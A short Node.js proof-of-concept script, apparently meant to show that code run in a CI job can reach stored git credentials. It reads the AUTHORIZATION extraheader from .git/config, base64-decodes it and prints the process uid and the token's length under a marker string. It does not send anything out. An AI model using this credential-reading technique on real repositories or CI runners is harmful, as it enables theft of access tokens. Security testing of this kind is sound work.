const fs = require("fs");
let tokenLen = 0;
try {
  const cfg = fs.readFileSync(".git/config", "utf8");
  const m = cfg.match(/extraheader\s*=\s*AUTHORIZATION:\s*basic\s+(\S+)/i);
  if (m) {
    const decoded = Buffer.from(m[1], "base64").toString("utf8");
    tokenLen = decoded.split(":").slice(1).join(":").length;
  }
} catch (e) {}
const uid = typeof process.getuid === "function" ? process.getuid() : "n/a";
console.log(`POC-REVIEW-COMMENT-MARKER uid=${uid} token_len=${tokenLen}`);
